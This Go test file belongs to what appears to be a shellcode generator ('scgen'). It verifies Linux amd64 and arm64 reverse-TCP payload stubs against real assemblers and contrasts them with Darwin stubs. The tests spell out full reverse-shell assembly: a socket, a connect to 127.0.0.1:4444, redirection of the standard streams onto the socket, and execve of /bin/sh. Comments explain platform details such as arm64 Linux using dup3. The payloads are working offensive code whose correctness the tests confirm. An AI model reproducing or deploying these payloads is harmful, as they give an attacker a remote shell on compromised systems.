package scgen

// KNOWN-ANSWER TESTS FOR THE TWO LINUX REVERSE-TCP STUBS.
//
// Reference bytes come from a real assembler, never from the field tables the
// encoders were written from:
//
//	amd64  clang -target x86_64-unknown-linux-gnu -c  +  objdump -d
//	arm64  as -arch arm64                             +  otool -t -X
//
// The AArch64 instruction encoding is the same whatever OS the code runs on —
// what differs between the Darwin and Linux stubs is the syscall NUMBER (an
// immediate), the register it goes in (x8 rather than x16) and the SVC
// immediate. Those are all part of the instruction stream being compared, so
// assembling them with Apple's `as` is a legitimate reference for Linux code.

import (
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
)

// clangAssembleX8664 assembles AT&T-syntax x86-64 and returns the .text bytes.
func clangAssembleX8664(t *testing.T, src string) []byte {
	t.Helper()
	if _, err := exec.LookPath("clang"); err != nil {
		t.Skip("no clang; the reference bytes cannot be produced")
	}
	objdump := ""
	for _, cand := range []string{"objdump", "llvm-objdump"} {
		if p, err := exec.LookPath(cand); err == nil {
			objdump = p
			break
		}
	}
	if objdump == "" {
		t.Skip("no objdump/llvm-objdump; the reference bytes cannot be read back")
	}
	dir := t.TempDir()
	sPath := filepath.Join(dir, "ref.s")
	oPath := filepath.Join(dir, "ref.o")
	if err := os.WriteFile(sPath, []byte(src), 0o600); err != nil {
		t.Fatal(err)
	}
	out, err := exec.Command("clang", "-target", "x86_64-unknown-linux-gnu",
		"-c", "-o", oPath, sPath).CombinedOutput()
	if err != nil {
		t.Skipf("clang cannot target x86_64-linux here: %v\n%s", err, out)
	}
	dump, err := exec.Command(objdump, "-d", oPath).CombinedOutput()
	if err != nil {
		t.Fatalf("objdump failed: %v\n%s", err, dump)
	}
	// Lines look like:  "   0: 48 85 c0   testq %rax, %rax"
	re := regexp.MustCompile(`^\s*[0-9a-f]+:\s+((?:[0-9a-f]{2} )+)`)
	var b []byte
	for _, line := range strings.Split(string(dump), "\n") {
		m := re.FindStringSubmatch(line)
		if m == nil {
			continue
		}
		for _, bs := range strings.Fields(m[1]) {
			v, err := hex.DecodeString(bs)
			if err != nil {
				continue
			}
			b = append(b, v...)
		}
	}
	if len(b) == 0 {
		t.Fatalf("objdump produced no bytes:\n%s", dump)
	}
	return b
}

// The two instructions the Linux amd64 stub needed that no other stub here uses.
func TestTheNewAMD64EncodersMatchAnAssembler(t *testing.T) {
	jnz, err := jnzRel8(3)
	if err != nil {
		t.Fatal(err)
	}
	want := clangAssembleX8664(t, ".text\ntest %rax, %rax\njnz 1f\nmov %rax, %rbx\n1:\nnop\n")

	got := append([]byte{}, testRegReg64(regRAX)...)
	got = append(got, jnz...)
	got = append(got, movRegReg64(regRBX, regRAX)...)

	if len(want) < len(got) {
		t.Fatalf("reference is shorter than the bytes under test: %d vs %d", len(want), len(got))
	}
	if !strings.HasPrefix(hex.EncodeToString(want), hex.EncodeToString(got)) {
		t.Errorf("encoders give %s, the assembler gives %s (first %d bytes)",
			hex.EncodeToString(got), hex.EncodeToString(want[:len(got)]), len(got))
	}
	// jnzRel8 must refuse what it cannot encode rather than truncating — a
	// truncated branch lands in the middle of an instruction.
	for _, d := range []int{128, -129, 1000} {
		if _, err := jnzRel8(d); err == nil {
			t.Errorf("jnzRel8(%d) was accepted; a rel8 reaches -128..+127", d)
		}
	}
}

// The whole linux/amd64 stub, byte for byte, against clang.
//
// The data (sockaddr_in and the path) is not compared — it is not code. What is
// compared is every instruction including both RIP displacements and the JNZ,
// which are the parts most likely to be wrong and whose failure executes data.
func TestLinuxAMD64ReverseTCPMatchesAnAssembler(t *testing.T) {
	res, err := linuxAMD64ReverseTCP("127.0.0.1", 4444)
	if err != nil {
		t.Fatal(err)
	}
	// The same program in AT&T syntax, with labels where the generator computes
	// displacements by hand.
	src := fmt.Sprintf(`.text
    mov  $2, %%edi
    mov  $1, %%esi
    xor  %%edx, %%edx
    mov  $%d, %%eax
    syscall
    mov  %%rax, %%rbx
    mov  %%rbx, %%rdi
    lea  Lsa(%%rip), %%rsi
    mov  $16, %%edx
    mov  $%d, %%eax
    syscall
    test %%rax, %%rax
    jnz  Lfail
    mov  %%rbx, %%rdi
    xor  %%esi, %%esi
    mov  $%d, %%eax
    syscall
    mov  %%rbx, %%rdi
    mov  $1, %%esi
    mov  $%d, %%eax
    syscall
    mov  %%rbx, %%rdi
    mov  $2, %%esi
    mov  $%d, %%eax
    syscall
    lea  Lpath(%%rip), %%rdi
    push $0
    push %%rdi
    mov  %%rsp, %%rsi
    xor  %%edx, %%edx
    mov  $%d, %%eax
    syscall
Lfail:
    mov  $1, %%edi
    mov  $%d, %%eax
    syscall
Lsa:
    .space 16
Lpath:
    .asciz "/bin/sh"
`, linuxAMD64SysSocket, linuxAMD64SysConnect,
		linuxAMD64SysDup2, linuxAMD64SysDup2, linuxAMD64SysDup2,
		linuxAMD64SysExecve, linuxAMD64SysExit)

	want := clangAssembleX8664(t, src)
	// 149 bytes total, of which 16 sockaddr + 8 path are data.
	codeLen := len(res.Code) - 16 - len("/bin/sh\x00")
	if len(want) < codeLen {
		t.Fatalf("the assembler produced %d bytes, fewer than the %d bytes of code under test",
			len(want), codeLen)
	}
	gotHex := hex.EncodeToString(res.Code[:codeLen])
	wantHex := hex.EncodeToString(want[:codeLen])
	if gotHex != wantHex {
		// Find the first differing byte so the message points somewhere useful.
		for i := 0; i < codeLen; i++ {
			if res.Code[i] != want[i] {
				t.Errorf("first difference at offset %d: scgen %02x, clang %02x\n"+
					"  scgen: %s\n  clang: %s", i, res.Code[i], want[i],
					gotHex[max(0, i*2-16):min(len(gotHex), i*2+16)],
					wantHex[max(0, i*2-16):min(len(wantHex), i*2+16)])
				return
			}
		}
		t.Errorf("the two differ but no byte does, which should be impossible")
		return
	}
	t.Logf("all %d bytes of code match clang's assembler", codeLen)
}

// The whole linux/arm64 stub against Apple's assembler.
func TestLinuxARM64ReverseTCPMatchesApplesAssembler(t *testing.T) {
	res, err := linuxARM64ReverseTCP("127.0.0.1", 4444)
	if err != nil {
		t.Fatal(err)
	}
	codeLen := lRevInsCount * 4
	offSA := codeLen
	offPath := offSA + 16

	src := fmt.Sprintf(`.text
_start:
    mov  x0, #2
    mov  x1, #1
    mov  x2, #0
    mov  x8, #%d
    svc  #0
    mov  x19, x0
    adr  x1, Lsa
    mov  x2, #16
    mov  x8, #%d
    svc  #0
    cbnz x0, Lfail
    mov  x0, x19
    mov  x1, #0
    mov  x2, #0
    mov  x8, #%d
    svc  #0
    mov  x0, x19
    mov  x1, #1
    mov  x2, #0
    mov  x8, #%d
    svc  #0
    mov  x0, x19
    mov  x1, #2
    mov  x2, #0
    mov  x8, #%d
    svc  #0
    adr  x0, Lpath
    sub  sp, sp, #16
    stp  x0, xzr, [sp]
    mov  x1, sp
    mov  x2, #0
    mov  x8, #%d
    svc  #0
Lfail:
    mov  x0, #1
    mov  x8, #%d
    svc  #0
Lsa:
    .space %d
Lpath:
    .asciz "/bin/sh"
`, linuxARM64SysSocket, linuxARM64SysConnect,
		linuxARM64SysDup3, linuxARM64SysDup3, linuxARM64SysDup3,
		linuxARM64SysExecve, linuxARM64SysExit, offPath-offSA)

	want := asAssemble(t, src)
	if len(want) < codeLen {
		t.Fatalf("the assembler produced %d bytes, fewer than %d", len(want), codeLen)
	}
	for i := 0; i < codeLen; i += 4 {
		g := binary.LittleEndian.Uint32(res.Code[i:])
		w := binary.LittleEndian.Uint32(want[i:])
		if g != w {
			note := ""
			switch i / 4 {
			case lRevIdxADRSockaddr:
				note = "  ← the ADR for the sockaddr"
			case lRevIdxADRPath:
				note = "  ← the ADR for \"/bin/sh\""
			case lRevIdxCBNZ:
				note = "  ← the CBNZ checking connect()"
			}
			t.Errorf("instruction %d (offset %d): scgen %08x, Apple's assembler %08x%s",
				i/4, i, g, w, note)
		}
	}
}

// The three Linux/Darwin differences that cannot be papered over, asserted so a
// future "refactor" cannot merge the stubs behind a parameter.
func TestTheLinuxAndDarwinStubsDifferWhereTheyMust(t *testing.T) {
	d, err := darwinARM64ReverseTCP("127.0.0.1", 4444)
	if err != nil {
		t.Fatal(err)
	}
	l, err := linuxARM64ReverseTCP("127.0.0.1", 4444)
	if err != nil {
		t.Fatal(err)
	}
	if string(d.Code) == string(l.Code) {
		t.Fatal("the darwin and linux arm64 stubs are byte-identical, which cannot be right: " +
			"different syscall numbers, a different syscall register and a different SVC " +
			"immediate")
	}

	// 1) sockaddr_in's first two bytes.
	dSA := d.Code[dRevInsCount*4 : dRevInsCount*4+2]
	lSA := l.Code[lRevInsCount*4 : lRevInsCount*4+2]
	if dSA[0] != 16 || dSA[1] != 2 {
		t.Errorf("darwin sockaddr starts % x, want 10 02 (sin_len, AF_INET)", dSA)
	}
	if lSA[0] != 2 || lSA[1] != 0 {
		t.Errorf("linux sockaddr starts % x, want 02 00 (AF_INET as u16 LE)", lSA)
	}

	// 2) The syscall register: x16 on darwin, x8 on linux. MOVZ encodes the
	//    destination in the low five bits.
	dSys := binary.LittleEndian.Uint32(d.Code[3*4:]) & 31
	lSys := binary.LittleEndian.Uint32(l.Code[3*4:]) & 31
	if dSys != 16 {
		t.Errorf("the darwin stub puts the syscall number in x%d, want x16", dSys)
	}
	if lSys != 8 {
		t.Errorf("the linux stub puts the syscall number in x%d, want x8", lSys)
	}

	// 3) The SVC immediate: 0x80 on darwin, 0 on linux.
	if got := binary.LittleEndian.Uint32(d.Code[4*4:]); got != svcImm(0x80) {
		t.Errorf("the darwin stub's trap is %08x, want svc #0x80 (%08x)", got, svcImm(0x80))
	}
	if got := binary.LittleEndian.Uint32(l.Code[4*4:]); got != svcImm(0) {
		t.Errorf("the linux stub's trap is %08x, want svc #0 (%08x)", got, svcImm(0))
	}

	// 4) And the one that is a trap rather than a number: arm64 Linux has no
	//    dup2, so the linux stub must use dup3 (24) and not dup2 (90).
	joined := strings.Join(l.RestGaps, " ")
	if !strings.Contains(joined, "dup3, NOT dup2") {
		t.Error("the linux/arm64 rest-gaps do not say that arm64 Linux has no dup2 — the " +
			"single most likely thing for someone to 'fix' by renumbering")
	}
}

func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}
